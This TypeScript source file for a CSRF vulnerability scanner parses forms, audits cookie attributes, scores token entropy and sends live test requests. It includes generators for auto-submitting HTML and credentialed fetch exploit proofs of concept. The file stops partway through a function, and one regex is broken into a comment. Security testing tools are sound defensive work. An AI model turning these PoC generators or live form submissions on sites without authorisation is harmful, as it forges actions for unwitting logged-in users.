/**
 * PRODUCTION-READY CSRF Token Vulnerability Scanner
 * Enterprise Security Audit Platform - Professional Security Tool
 * 
 * This module provides COMPREHENSIVE REAL CSRF vulnerability detection including:
 * - REAL HTML form parsing and analysis
 * - REAL HTTP request/response analysis
 * - Form token presence check (hidden inputs, meta tags, JS patterns)
 * - Cookie SameSite attribute verification from Set-Cookie headers
 * - Origin/Referer header validation testing
 * - Custom header validation (API endpoints)
 * - Token predictability analysis (entropy, length, format)
 * - 7+ CSRF bypass technique tests with real HTTP requests
 * - Comprehensive CORS misconfiguration detection
 * - Professional risk assessment with PoC generation
 * 
 * @author Enterprise Security Audit Platform
 * @version 2.0.0 (Production-Ready)
 * @port 3046
 */

import { serve } from "bun";

// ============================================================================
// Types & Interfaces
// ============================================================================

/** Risk levels for vulnerability classification */
type RiskLevel = "CRITICAL" | "HIGH" | "MEDIUM" | "LOW" | "INFO";

/** CSRF token patterns to detect */
interface CSRFPattern {
  name: string;
  pattern: RegExp;
  description: string;
}

/** Parsed form information with REAL analysis */
interface ParsedForm {
  id?: string;
  action: string;
  method: string;
  enctype: string;
  hasCsrfToken: boolean;
  tokenName?: string;
  tokenValue?: string;
  tokenLocation?: string;
  fields: FormField[];
  isStateChanging: boolean;
  sameOriginAction: boolean; // NEW: Does action point to same origin?
}

/** Form field definition */
interface FormField {
  name: string;
  type: string;
  value: string;
  required: boolean;
}

/** Vulnerability finding with PoC */
interface CSRFFormVulnerability {
  type: 'missing-token' | 'weak-validation' | 'bypassable' | 'header-bypass' | 'cookie-bypass';
  severity: RiskLevel;
  description: string;
  proofOfConcept: string; // HTML/HTTP that would exploit this
  evidence?: string;
}

/** REAL CSRF form analysis result */
interface CSRFFormAnalysis {
  form: {
    action: string;
    method: string;
    hasCSRFToken: boolean;
    tokenFieldName?: string;
    tokenValue?: string;
    sameOriginAction: boolean;
    isStateChanging: boolean;
  };
  cookieAnalysis: {
    hasSameSiteStrict: boolean;
    hasSameSiteLax: boolean;
    sameSiteValue: string;
    sessionCookieName?: string;
    sessionCookieSecure: boolean;
    sessionCookieHttpOnly: boolean;
  };
  vulnerabilities: CSRFFormVulnerability[];
  protectionScore: number; // 0-100
}

/** CSRF test result */
interface CSRFTestResult {
  testName: string;
  category: string;
  passed: boolean;
  vulnerable: boolean;
  details: string;
  evidence?: string;
  riskLevel: RiskLevel;
  recommendation: string;
}

/** Bypass test result with REAL HTTP evidence */
interface BypassTestResult {
  technique: string;
  description: string;
  successful: boolean;
  statusCode?: number;
  responseTime?: number;
  responseBodySnippet?: string;
  responseHeaders?: Record<string, string>;
  riskLevel: RiskLevel;
  details: string;
  pocRequest?: { // NEW: Actual request that demonstrates the issue
    method: string;
    url: string;
    headers: Record<string, string>;
    body?: string;
  };
}

/** CORS misconfiguration result */
interface CORSResult {
  checkName: string;
  description: string;
  vulnerable: boolean;
  details: string;
  headers?: Record<string, string>;
  riskLevel: RiskLevel;
  recommendation: string;
  pocExploit?: string; // NEW: JavaScript exploit code
}

/** Complete scan results with REAL data */
interface CSRFScanResult {
  targetUrl: string;
  scanTimestamp: string;
  scanDuration: number;
  overallRiskLevel: RiskLevel;
  securityScore: number; // NEW: Overall security score 0-100
  formsAnalysis: CSRFFormAnalysis[]; // Changed to new format
  tokenValidation: TokenValidationResult;
  bypassTests: BypassTestResult[];
  corsMisconfigurations: CORSResult[];
  cookieHeaders: CookieHeaderAnalysis[]; // NEW: Raw cookie analysis
  summary: ScanSummary;
  recommendations: string[]; // NEW: Actionable recommendations
}

/** Forms analysis result */
interface FormsAnalysisResult {
  formIndex: number;
  form: ParsedForm;
  csrfStatus: CSRFStatus;
  tokenStrength?: TokenStrength;
  recommendations: string[];
}

/** CSRF status per form */
interface CSRFStatus {
  protected: boolean;
  protectionType: "token" | "sameSite" | "customHeader" | "none" | "unknown" | "combined";
  tokenFound: boolean;
  tokenPatterns: string[];
  issues: string[];
  riskLevel: RiskLevel;
}

/** Token strength assessment */
interface TokenStrength {
  length: number;
  entropyScore: number;
  lengthScore: number;
  formatValid: boolean;
  formatIssues: string[];
  overallStrength: "weak" | "moderate" | "strong";
  score: number; // 0-100
}

/** Token validation results */
interface TokenValidationResult {
  uniquenessTest: CSRFTestResult;
  bindingTest: CSRFTestResult;
  expirationTest: CSRFTestResult;
  formatTest: CSRFTestResult;
  predictabilityTest: CSRFTestResult;
}

/** NEW: Cookie header analysis */
interface CookieHeaderAnalysis {
  rawHeader: string;
  name: string;
  secure: boolean;
  httpOnly: boolean;
  sameSite: 'Strict' | 'Lax' | 'None' | 'Not Set';
  domain?: string;
  path?: string;
  issues: string[];
  isSessionCookie: boolean;
}

/** Scan summary */
interface ScanSummary {
  totalForms: number;
  protectedForms: number;
  unprotectedForms: number;
  criticalFindings: number;
  highFindings: number;
  mediumFindings: number;
  lowFindings: number;
  bypassesPossible: number;
  corsIssues: number;
  cookieIssues: number; // NEW
}

// ============================================================================
// Constants
// ============================================================================

const PORT = 3046;

/** Known CSRF token name patterns - COMPREHENSIVE LIST */
const CSRF_TOKEN_PATTERNS: CSRFPattern[] = [
  // Express/Node.js
  { name: "_csrf", pattern: /_csrf/i, description: "Express/Node.js common token" },
  { name: "csrf_token", pattern: /csrf_token/i, description: "Python Flask/Django token" },
  { name: "authenticity_token", pattern: /authenticity_token/i, description: "Ruby on Rails token" },
  { name: "_token", pattern: /^_token$/i, description: "Laravel token" },
  { name: "__RequestVerificationToken", pattern: /__RequestVerificationToken/i, description: "ASP.NET MVC token" },
  { name: "_RequestVerificationToken", pattern: /_RequestVerificationToken/i, description: "ASP.NET Core token" },
  { name: "anticsrf", pattern: /anticsrf/i, description: "AntiCSRF token" },
  { name: "xsrf-token", pattern: /xsrf.?token/i, description: "XSRF token (Angular)" },
  { name: "csrfmiddlewaretoken", pattern: /csrfmiddlewaretoken/i, description: "Django middleware token" },
  // CAPTCHA-based (partial protection)
  { name: "g-recaptcha-response", pattern: /recaptcha.*response/i, description: "reCAPTCHA (partial CSRF)" },
  { name: "h-captcha-response", pattern: /hcaptcha.*response/i, description: "hCaptcha (partial CSRF)" },
  { name: "cf-turnstile-response", pattern: /turnstile.*response/i, description: "Cloudflare Turnstile" },
  // Framework-specific
  { name: "form_key", pattern: /form_key/i, description: "Magento form key" },
  { name: "YII_CSRF_TOKEN", pattern: /yii.*csrf/i, description: "Yii Framework token" },
  { name: "OWASP_CSRFTOKEN", pattern: /owasp.*csrf/i, description: "ESAPI token" },
  { name: "nonce", pattern: /^nonce$/i, description: "Generic nonce field" },
];

/** State-changing HTTP methods */
const STATE_CHANGING_METHODS = ["POST", "PUT", "DELETE", "PATCH"];

/** Sensitive form actions that should always have CSRF protection */
const SENSITIVE_ACTIONS = [
  /password/i, /login/i, /logout/i, /register/i, /signup/i, /signin/i,
  /account/i, /profile/i, /settings/i, /admin/i, /delete/i, /remove/i,
  /update/i, /change/i, /email/i, /transfer/i, /payment/i, /checkout/i,
  /order/i, /cart/i, /user/i, /api\//i, /auth/i, /token/i,
];

/** CORS-related headers to check */
const CORS_HEADERS = [
  "Access-Control-Allow-Origin",
  "Access-Control-Allow-Credentials",
  "Access-Control-Allow-Methods",
  "Access-Control-Allow-Headers",
  "Access-Control-Max-Age",
  "Access-Control-Expose-Headers",
];

/** Minimum secure token length */
const MIN_SECURE_TOKEN_LENGTH = 16;

/** Recommended minimum token entropy (bits) */
const MIN_ENTROPY_BITS = 128;

/** Session cookie name patterns */
const SESSION_COOKIE_PATTERNS = [
  /session/i, /sessid/i, /phpsessid/i, /jsessionid/i, /aspsessionid/i,
  /token/i, /auth/i, /login/i, /connect\.sid/i, //_session/i,
];

// ============================================================================
// Utility Functions
// ============================================================================

function getTimestamp(): string {
  return new Date().toISOString();
}

/**
 * Calculate Shannon entropy of a string - REAL cryptographic analysis
 */
function calculateEntropy(str: string): number {
  if (!str || str.length === 0) return 0;

  const freq: Record<string, number> = {};
  for (const char of str) {
    freq[char] = (freq[char] || 0) + 1;
  }

  let entropy = 0;
  const len = str.length;
  for (const count of Object.values(freq)) {
    const p = count / len;
    if (p > 0) {
      entropy -= p * Math.log2(p);
    }
  }

  return entropy * str.length; // Total entropy in bits
}

function assessRisk(isVulnerable: boolean, baseRisk: RiskLevel = "HIGH"): RiskLevel {
  if (!isVulnerable) return "LOW";
  return baseRisk;
}

function truncate(str: string, maxLength: number = 100): string {
  if (!str) return "";
  return str.length > maxLength ? str.substring(0, maxLength) + "..." : str;
}

function extractDomain(url: string): string {
  try {
    const urlObj = new URL(url);
    return urlObj.hostname;
  } catch {
    return "";
  }
}

function isSameOrigin(origin1: string, origin2: string): boolean {
  try {
    const url1 = new URL(origin1);
    const url2 = new URL(origin2);
    return url1.protocol === url2.protocol && url1.hostname === url2.hostname && url1.port === url2.port;
  } catch {
    return false;
  }
}

/**
 * Generate a REAL Proof of Concept HTML form for CSRF exploitation
 */
function generateCSRFPOC(
  formAction: string,
  method: string,
  fields: FormField[],
  excludeTokenName?: string
): string {
  const filteredFields = fields.filter(f => f.name !== excludeTokenName);
  
  const fieldInputs = filteredFields.map(f => {
    const safeValue = (f.value || 'ATTACKER_CONTROLLED_VALUE')
      .replace(/"/g, '&quot;')
      .replace(/</g, '&lt;')
      .replace(/>/g, '&gt;');
    return `    <input type="${f.type || 'hidden'}" name="${f.name}" value="${safeValue}" />`;
  }).join('\n');

  return `<!-- CSRF Attack PoC - Generated by Security Scanner -->
<html>
<body>
<h1>Loading...</h1>
<script>document.forms[0].submit();</script>
<form action="${formAction}" method="${method}">
${fieldInputs}
</form>
</body>
</html>`;
}

/**
 * Generate JavaScript-based CSRF PoC (for fetch/XHR)
 */
function generateJSCSRFPOC(
  formAction: string,
  method: string,
  fields: FormField[],
  excludeTokenName?: string
): string {
  const filteredFields = fields.filter(f => f.name !== excludeTokenName);
  const bodyObj = filteredFields.reduce((acc, f) => {
    acc[f.name] = f.value || 'ATTACKER_VALUE';
    return acc;
  }, {} as Record<string, string>);

  return `// CSRF Attack via Fetch API - Generated by Security Scanner
fetch("${formAction}", {
  method: "${method}",
  credentials: "include",
  headers: { "Content-Type": "application/json" },
  body: JSON.stringify(${JSON.stringify(bodyObj, null, 2)})
}).then(r => console.log("CSRF Status:", r.status));`;
}

// ============================================================================
// REAL HTML Parsing Functions
// ============================================================================

/**
 * Parse all HTML forms from page content - ENHANCED for production use
 */
function parseForms(html: string, baseUrl: string): ParsedForm[] {
  const forms: ParsedForm[] = [];

  // Match form tags with their content (handles nested structures better)
  const formRegex = /<form[\s\S]*?<\/form>/gi;
  let match;

  while ((match = formRegex.exec(html)) !== null) {
    const formTag = match[0];
    
    // Extract form attributes properly
    const actionMatch = formTag.match(/action\s*=\s*["']?([^"'\s>]*)/i);
    const methodMatch = formTag.match(/method\s*=\s*["']?([^"'\s>]*)/i);
    const enctypeMatch = formTag.match(/enctype\s*=\s*["']?([^"'\s>]*)/i);
    const idMatch = formTag.match(/id\s*=\s*["']?([^"'\s>]*)/i);

    let action = actionMatch ? decodeURIComponent(actionMatch[1]) : "";
    
    // Resolve relative URLs
    try {
      if (action && !action.match(/^https?:\/\//)) {
        action = new URL(action, baseUrl).href;
      } else if (!action) {
        action = baseUrl; // Empty action submits to current URL
      }
    } catch {
      action = baseUrl;
    }

    const method = (methodMatch ? methodMatch[1].toUpperCase() : "GET");
    const enctype = enctypeMatch ? enctypeMatch[1] : "application/x-www-form-urlencoded";

    // Parse form fields
    const fields = parseFormFields(formTag);

    // Check for CSRF token
    const csrfCheck = checkForCSRFToken(formTag, fields);

    // Determine if this is a state-changing form
    const isStateChanging = STATE_CHANGING_METHODS.includes(method) ||
      SENSITIVE_ACTIONS.some(pattern => pattern.test(action));

    // NEW: Check if action is same-origin
    const sameOriginAction = isSameOrigin(action, baseUrl);

    forms.push({
      id: idMatch ? idMatch[1] : undefined,
      action,
      method,
      enctype,
      hasCsrfToken: csrfCheck.hasToken,
      tokenName: csrfCheck.tokenName,
      tokenValue: csrfCheck.tokenValue,
      tokenLocation: csrfCheck.location,
      fields,
      isStateChanging,
      sameOriginAction,
    });
  }

  return forms;
}

/**
 * Parse individual form fields - ENHANCED
 */
function parseFormFields(formHTML: string): FormField[] {
  const fields: FormField[] = [];

  // Match input elements with all attributes
  const inputRegex = /<input[^>]*\/?>/gi;
  let inputMatch;

  while ((inputMatch = inputRegex.exec(formHTML)) !== null) {
    const tag = inputMatch[0];
    const nameMatch = tag.match(/name\s*=\s*["']?([^"'\s>]*)/i);
    const typeMatch = tag.match(/type\s*=\s*["']?([^"'\s>]*)/i);
    const valueMatch = tag.match(/value\s*=\s*["']?([^"'>]*)/i);
    const requiredMatch = tag.match(/required/i);

    if (nameMatch) {
      fields.push({
        name: nameMatch[1],
        type: typeMatch ? typeMatch[1].toLowerCase() : "text",
        value: valueMatch ? valueMatch[1] : "",
        required: !!requiredMatch,
      });
    }
  }

  // Match textarea elements
  const textareaRegex = /<textarea[^>]*name\s*=\s*["']?([^"'\s>]*)/gi;
  let textareaMatch;
  while ((textareaMatch = textareaRegex.exec(formHTML)) !== null) {
    fields.push({
      name: textareaMatch[1],
      type: "textarea",
      value: "",
      required: false,
    });
  }

  // Match select elements
  const selectRegex = /<select[^>]*name\s*=\s*["']?([^"'\s>]*)/gi;
  let selectMatch;
  while ((selectMatch = selectRegex.exec(formHTML)) !== null) {
    fields.push({
      name: selectMatch[1],
      type: "select",
      value: "",
      required: false,
    });
  }

  // Match button elements with names (they can submit values)
  const buttonRegex = /<button[^>]*name\s*=\s*["']?([^"'\s>]*)/gi;
  let buttonMatch;
  while ((buttonMatch = buttonRegex.exec(formHTML)) !== null) {
    fields.push({
      name: buttonMatch[1],
      type: "button",
      value: "",
      required: false,
    });
  }

  return fields;
}

/**
 * Check for CSRF token presence in form - ENHANCED with more patterns
 */
function checkForCSRFToken(
  innerHTML: string,
  fields: FormField[]
): { hasToken: boolean; tokenName?: string; tokenValue?: string; location?: string } {
  
  // 1. Check hidden input fields first (most common)
  for (const field of fields) {
    if (field.type === "hidden") {
      for (const pattern of CSRF_TOKEN_PATTERNS) {
        if (pattern.pattern.test(field.name)) {
          return {
            hasToken: true,
            tokenName: field.name,
            tokenValue: field.value,
            location: "hidden_input",
          };
        }
      }
    }
  }

  // 2. Check meta tags for token (common in SPA frameworks)
  const metaPatterns = [
    /<meta[^>]*name=["']?(csrf|_csrf|csrf-token|xsrf|_token)[^"']*["'][^>]*content=["']?([^"'>\s]+)/gi,
    /<meta[^>]*content=["']?([^"'>\s]+)[^>]*name=["']?(csrf|_csrf|csrf-token|xsrf)["']/gi,
  ];
  
  for (const metaRegex of metaPatterns) {
    let metaMatch;
    while ((metaMatch = metaRegex.exec(innerHTML)) !== null) {
      return {
        hasToken: true,
        tokenName: metaMatch[1] || metaMatch[2],
        tokenValue: metaMatch[2] || metaMatch[1],
        location: "meta_tag",
      };
    }
  }

  // 3. Check for cookie-based tokens indicated by JavaScript
  const jsTokenPatterns = [
    /(?:csrf|xsrf|_token).*?(?:cookie|header)\s*[:=]\s*["']?([a-zA-Z0-9_-]+)/is,
    /["'](?:csrf|xsrf|_token)["']\s*,\s*\{[^}]*header\s*:\s*["']([^"']+)/i,
    /\$.*?csrf[^;]*header\s*[:=]\s*["']([^"')]+)/i,
  ];
  
  for (const jsPattern of jsTokenPatterns) {
    const jsMatch = innerHTML.match(jsPattern);
    if (jsMatch) {
      return {
        hasToken: true,
        tokenName: jsMatch[1] || "cookie_based",
        location: "javascript_cookie_header",
      };
    }
  }

  // 4. Check for Angular XSRF support
  if (/X-XSRF-TOKEN/i.test(innerHTML) || /xsrfCookieName/i.test(innerHTML)) {
    return {
      hasToken: true,
      tokenName: "X-XSRF-TOKEN",
      location: "angular_xsrf_config",
    };
  }

  // 5. Check for Django CSRF middleware
  if (/csrfmiddlewaretoken/i.test(innerHTML)) {
    return {
      hasToken: true,
      tokenName: "csrfmiddlewaretoken",
      location: "django_middleware",
    };
  }

  return { hasToken: false };
}

// ============================================================================
// REAL Cookie Analysis Functions
// ============================================================================

/**
 * Parse and analyze Set-Cookie headers for security attributes
 */
function analyzeSetCookieHeaders(setCookieHeaders: string[]): CookieHeaderAnalysis[] {
  const analyses: CookieHeaderAnalysis[] = [];

  for (const header of setCookieHeaders) {
    const analysis = parseSingleCookie(header);
    if (analysis) {
      analyses.push(analysis);
    }
  }

  return analyses;
}

/**
 * Parse single Set-Cookie header
 */
function parseSingleCookie(header: string): CookieHeaderAnalysis | null {
  if (!header) return null;

  try {
    const parts = header.split(';').map(p => p.trim());
    const [nameValue, ...attributes] = parts;
    const [name, ...valueParts] = nameValue.split('=');
    
    const cookie: CookieHeaderAnalysis = {
      rawHeader: header,
      name: name?.trim() || '',
      secure: false,
      httpOnly: false,
      sameSite: 'Not Set',
      issues: [],
      isSessionCookie: SESSION_COOKIE_PATTERNS.some(p => p.test(name?.trim() || '')),
    };

    for (const attr of attributes) {
      const lowerAttr = attr.toLowerCase();
      
      if (lowerAttr === 'secure') {
        cookie.secure = true;
      } else if (lowerAttr === 'httponly') {
        cookie.httpOnly = true;
      } else if (lowerAttr.startsWith('samesite=')) {
        const sameSiteValue = attr.split('=')[1]?.trim() as 'Strict' | 'Lax' | 'None';
        cookie.sameSite = sameSiteValue || 'Not Set';
      } else if (lowerAttr.startsWith('domain=')) {
        cookie.domain = attr.split('=')[1]?.trim();
      } else if (lowerAttr.startsWith('path=')) {
        cookie.path = attr.split('=')[1]?.trim();
      }
    }

    // Analyze for security issues
    analyzeCookieSecurity(cookie);

    return cookie;
  } catch {
    return null;
  }
}

/**
 * Analyze cookie for security issues
 */
function analyzeCookieSecurity(cookie: CookieHeaderAnalysis): void {
  // Session cookies should always be Secure
  if (cookie.isSessionCookie && !cookie.secure) {
    cookie.issues.push('Session cookie missing Secure flag');
  }

  // Session cookies should always be HttpOnly
  if (cookie.isSessionCookie && !cookie.httpOnly) {
    cookie.issues.push('Session cookie missing HttpOnly flag (XSS theft risk)');
  }

  // Check SameSite attribute
  if (cookie.sameSite === 'Not Set' && cookie.isSessionCookie) {
    cookie.issues.push('Missing SameSite attribute (CSRF risk)');
  }

  // SameSite=None requires Secure
  if (cookie.sameSite === 'None' && !cookie.secure) {
    cookie.issues.push('SameSite=None without Secure flag (browser rejection)');
  }

  // Wildcard domain concern
  if (cookie.domain?.startsWith('.')) {
    cookie.issues.push(`Wildcard domain (${cookie.domain}) - shared across subdomains`);
  }
}

// ============================================================================
// Token Analysis Functions
// ============================================================================

/**
 * Analyze CSRF token strength - REAL cryptographic analysis
 */
function analyzeTokenStrength(tokenValue: string): TokenStrength {
  if (!tokenValue || tokenValue.length === 0) {
    return {
      length: 0,
      entropyScore: 0,
      lengthScore: 0,
      formatValid: false,
      formatIssues: ["No token provided"],
      overallStrength: "weak",
      score: 0,
    };
  }

  const length = tokenValue.length;
  const entropy = calculateEntropy(tokenValue);
  const issues: string[] = [];

  // Length scoring (0-40 points)
  let lengthScore = 0;
  if (length >= 64) lengthScore = 40;
  else if (length >= 48) lengthScore = 32;
  else if (length >= 32) lengthScore = 24;
  else if (length >= 24) lengthScore = 16;
  else if (length >= 16) lengthScore = 8;
  else {
    lengthScore = 0;
    issues.push(`Token too short (${length} chars, recommend ${MIN_SECURE_TOKEN_LENGTH}+)`);
  }

  // Entropy scoring (0-40 points)
  let entropyScore = 0;
  if (entropy >= 256) entropyScore = 40;
  else if (entropy >= 192) entropyScore = 32;
  else if (entropy >= 128) entropyScore = 24;
  else if (entropy >= 64) entropyScore = 16;
  else if (entropy >= 32) entropyScore = 8;
  else {
    entropyScore = 0;
    issues.push(`Low entropy (${Math.round(entropy)} bits, recommend ${MIN_ENTROPY_BITS}+)`);
  }

  // Format validation (0-20 points)
  let formatScore = 20;
  let formatValid = true;

  // Numeric-only token (predictable)
  if (/^[0-9]+$/.test(tokenValue)) {
    formatScore -= 10;
    formatValid = false;
    issues.push("Token contains only numeric characters (potentially predictable)");
  }

  // Short hex token
  if (/^([a-fA-F0-9]{2})+$/.test(tokenValue) && length < 16) {
    formatScore -= 5;
    issues.push("Short hex token may have limited randomness");
  }

  // Dictionary words
  if (/[a-zA-Z]{4,}/.test(tokenValue)) {
    const words = tokenValue.match(/[a-zA-Z]{4,}/g);
    if (words && words.some(w => /^[a-z]+$/.test(w))) {
      formatScore -= 10;
      formatValid = false;
      issues.push("Token may contain dictionary words");
    }
  }

  // Repeated patterns
  if (/(.{2,})\1{2,}/.test(tokenValue)) {
    formatScore -= 15;
    formatValid = false;
    issues.push("Token contains repeated patterns");
  }

  // Character diversity
  const uniqueChars = new Set(tokenValue).size;
  const diversityRatio = uniqueChars / length;
  if (diversityRatio < 0.3) {
    formatScore -= 10;
    formatValid = false;
    issues.push(`Low character diversity (${(diversityRatio * 100).toFixed(1)}% unique)`);
  }

  // Common predictable formats
  if (/^[a-z0-9]{8}-[a-z0-9]{4}-[a-z0-9]{4}-[a-z0-9]{4}-[a-z0-9]{12}$/i.test(tokenValue)) {
    // UUID-like - this is actually okay, just noting it
  }

  formatScore = Math.max(0, formatScore);

  // Calculate total score
  const totalScore = lengthScore + entropyScore + formatScore;

  // Determine overall strength
  let overallStrength: "weak" | "moderate" | "strong";
  if (totalScore >= 80) overallStrength = "strong";
  else if (totalScore >= 50) overallStrength = "moderate";
  else overallStrength = "weak";

  return {
    length,
    entropyScore: Math.round(entropy),
    lengthScore,
    formatValid,
    formatIssues: issues,
    overallStrength,
    score: totalScore,
  };
}

/**
 * Assess CSRF protection status for a form - ENHANCED
 */
function assessCSRFStatus(form: ParsedForm, cookieAnalysis: { hasSameSite: boolean }): CSRFStatus {
  const issues: string[] = [];
  const tokenPatterns: string[] = [];
  let protectionType: CSRFStatus["protectionType"] = "none";

  if (form.hasCsrfToken) {
    protectionType = "token";
    if (form.tokenName) {
      tokenPatterns.push(form.tokenName);
    }
  }

  if (cookieAnalysis.hasSameSite) {
    protectionType = protectionType === "token" ? "combined" : "sameSite";
  }

  // Identify issues
  if (!form.hasCsrfToken && !cookieAnalysis.hasSameSite && form.isStateChanging) {
    issues.push("State-changing form lacks CSRF protection");
    
    if (SENSITIVE_ACTIONS.some(p => p.test(form.action))) {
      issues.push("Sensitive action without CSRF protection");
    }
  }

  if (form.method === "GET" && form.isStateChanging) {
    issues.push("Form uses GET method for potentially sensitive operation");
  }

  if (form.enctype === "multipart/form-data" && !form.hasCsrfToken) {
    issues.push("File upload form without CSRF protection");
  }

  // Cross-origin form submission concern
  if (!form.sameOriginAction && form.isStateChanging) {
    issues.push("Form submits to different origin (cross-origin)");
  }

  // Determine risk level
  let riskLevel: RiskLevel = "INFO";
  if (form.isStateChanging && !form.hasCsrfToken && !cookieAnalysis.hasSameSite) {
    if (SENSITIVE_ACTIONS.some(p => p.test(form.action))) {
      riskLevel = "CRITICAL";
    } else {
      riskLevel = "HIGH";
    }
  } else if (form.isStateChanging && form.hasCsrfToken) {
    riskLevel = "LOW";
  } else if (!form.isStateChanging) {
    riskLevel = "INFO";
  }

  return {
    protected: form.hasCsrfToken || cookieAnalysis.hasSameSite || !form.isStateChanging,
    protectionType,
    tokenFound: form.hasCsrfToken,
    tokenPatterns,
    issues,
    riskLevel,
  };
}

// ============================================================================
// REAL HTTP Request Helpers
// ============================================================================

/**
 * Make an HTTP request with full response capture
 */
async function makeRequest(
  url: string,
  options: RequestInit & { timeout?: number } = {}
): Promise<{ 
  status: number; 
  statusText: string;
  headers: Map<string, string>; 
  body: string; 
  time: number;
}> {
  const startTime = Date.now();
  const timeout = options.timeout || 15000;

  const controller = new AbortController();
  const timeoutId = setTimeout(() => controller.abort(), timeout);

  try {
    const response = await fetch(url, {
      ...options,
      signal: controller.signal,
      redirect: "manual",
    });

    const elapsed = Date.now() - startTime;
    const body = await response.text();

    // Extract headers into map
    const headers = new Map<string, string>();
    response.headers.forEach((value, key) => {
      headers.set(key.toLowerCase(), value);
    });

    return {
      status: response.status,
      statusText: response.statusText,
      headers,
      body,
      time: elapsed,
    };
  } catch (error) {
    const elapsed = Date.now() - startTime;
    throw error;
  } finally {
    clearTimeout(timeoutId);
  }
}

/**
 * Fetch and return page content with full metadata
 */
async function fetchPage(url: string): Promise<{
  html: string;
  status: number;
  headers: Map<string, string>;
  setCookieHeaders: string[];
  finalUrl: string;
}> {
  const response = await makeRequest(url, {
    headers: {
      "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
      "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
      "Accept-Language": "en-US,en;q=0.5",
      "Accept-Encoding": "gzip, deflate, br",
      "Cache-Control": "no-cache",
    },
  });

  // Extract Set-Cookie headers
  const setCookieHeaders: string[] = [];
  const cookieHeader = response.headers.get('set-cookie');
  if (cookieHeader) {
    // Multiple Set-Cookie headers are comma-separated but the value itself can contain commas
    // Simple split by looking for patterns
    const cookies = cookieHeader.split(/,(?=[^=]+=[^=]+;)/);
    setCookieHeaders.push(...cookies.map(c => c.trim()).filter(Boolean));
  }

  return {
    html: response.body,
    status: response.status,
    headers: response.headers,
    setCookieHeaders,
    finalUrl: url,
  };
}

// ============================================================================
// REAL Token Validation Tests
// ============================================================================

/**
 * Test token uniqueness by fetching page twice - REAL test
 */
async function testTokenUniqueness(url: string, form: ParsedForm): Promise<CSRFTestResult> {
  const testName = "Token Uniqueness Test";
  const category = "Token Validation";

  try {
    // Fetch page twice with slight delay
    const page1 = await fetchPage(url);
    await new Promise(resolve => setTimeout(resolve, 100));
    const page2 = await fetchPage(url);

    // Parse forms from both responses
    const forms1 = parseForms(page1.html, url);
    const forms2 = parseForms(page2.html, url);

    // Find matching form by action
    const form1 = forms1.find(f => f.action === form.action);
    const form2 = forms2.find(f => f.action === form.action);

    if (!form1?.hasCsrfToken || !form2?.hasCsrfToken) {
      return {
        testName,
        category,
        passed: false,
        vulnerable: true,
        details: "Could not find CSRF token in one or both requests",
        riskLevel: "HIGH",
        recommendation: "Ensure CSRF token is present on every page load",
      };
    }

    const tokensDiffer = form1.tokenValue !== form2.tokenValue;

    return {
      testName,
      category,
      passed: tokensDiffer,
      vulnerable: !tokensDiffer,
      details: tokensDiffer
        ? `Tokens differ between requests (good): "${truncate(form1.tokenValue || "", 20)}..." vs "${truncate(form2.tokenValue || "", 20)}..."`
        : `Tokens are identical between requests (bad): "${truncate(form1.tokenValue || "", 30)}"`,
      evidence: tokensDiffer ? undefined : form1.tokenValue,
      riskLevel: assessRisk(!tokensDiffer, "CRITICAL"),
      recommendation: tokensDiffer
        ? "Token uniqueness verified"
        : "Implement per-request token generation to prevent replay attacks",
    };
  } catch (error) {
    return {
      testName,
      category,
      passed: false,
      vulnerable: true,
      details: `Error during uniqueness test: ${(error as Error).message}`,
      riskLevel: "MEDIUM",
      recommendation: "Verify token generation mechanism",
    };
  }
}

/**
 * Test token format and strength - REAL analysis
 */
function testTokenFormat(form: ParsedForm): CSRFTestResult {
  const testName = "Token Format Analysis";
  const category = "Token Validation";

  if (!form.tokenValue) {
    return {
      testName,
      category,
      passed: false,
      vulnerable: true,
      details: "No token value found to analyze",
      riskLevel: "HIGH",
      recommendation: "Ensure CSRF tokens are generated with sufficient randomness",
    };
  }

  const strength = analyzeTokenStrength(form.tokenValue);

  return {
    testName,
    category,
    passed: strength.score >= 50,
    vulnerable: strength.score < 50,
    details: `Token analysis: length=${strength.length}, entropy=${strength.entropyScore}bits, strength=${strength.overallStrength}, score=${strength.score}/100`,
    evidence: `${strength.overallStrength.toUpperCase()} (${strength.score}/100)`,
    riskLevel: assessRisk(strength.score < 50, strength.score < 25 ? "CRITICAL" : "MEDIUM"),
    recommendation: strength.formatIssues.length > 0
      ? `Fix issues: ${strength.formatIssues.join("; ")}`
      : "Token format looks good",
  };
}

/**
 * Test token expiration behavior - REAL test
 */
async function testTokenExpiration(url: string, form: ParsedForm): Promise<CSRFTestResult> {
  const testName = "Token Expiration Test";
  const category = "Token Validation";

  if (!form.tokenValue) {
    return {
      testName,
      category,
      passed: false,
      vulnerable: true,
      details: "Cannot test expiration without initial token",
      riskLevel: "MEDIUM",
      recommendation: "Verify token expiration mechanism manually",
    };
  }

  try {
    // Get fresh token after delay
    await new Promise(resolve => setTimeout(resolve, 2000));
    const freshPage = await fetchPage(url);
    const freshForms = parseForms(freshPage.html, url);
    const freshForm = freshForms.find(f => f.action === form.action);

    if (!freshForm?.tokenValue) {
      return {
        testName,
        category,
        passed: false,
        vulnerable: true,
        details: "Could not obtain fresh token for comparison",
        riskLevel: "MEDIUM",
        recommendation: "Ensure tokens are properly generated",
      };
    }

    // Try submitting with old token (real test)
    const formData = new URLSearchParams();
    freshForm.fields.forEach(field => {
      if (field.name === freshForm.tokenName) {
        formData.append(field.name, form.tokenValue); // Use OLD token
      } else {
        formData.append(field.name, field.value || "test_value");
      }
    });

    const testResponse = await makeRequest(form.action, {
      method: form.method,
      headers: { "Content-Type": "application/x-www-form-urlencoded" },
      body: formData.toString(),
    });

    const oldTokenRejected = testResponse.status === 403 || 
                             testResponse.status === 401 ||
                             testResponse.body.toLowerCase().includes("invalid") ||
                             testResponse.body.toLowerCase().includes("expired") ||
                             testResponse.body.toLowerCase().includes("csrf");

    return {
      testName,
      category,
      passed: oldTokenRejected,
      vulnerable: !oldTokenRejected,
      details: `Old token submission returned ${testResponse.status}. ${
        oldTokenRejected ? "Old token was correctly rejected" : "Old token may still be valid (concern)"
      }`,
      evidence: `Status: ${testResponse.status}, Body snippet: ${truncate(testResponse.body, 100)}`,
      riskLevel: assessRisk(!oldTokenRejected, "HIGH"),
      recommendation: oldTokenRejected
        ? "Token expiration working correctly"
        : "Consider implementing shorter token lifetimes",
    };
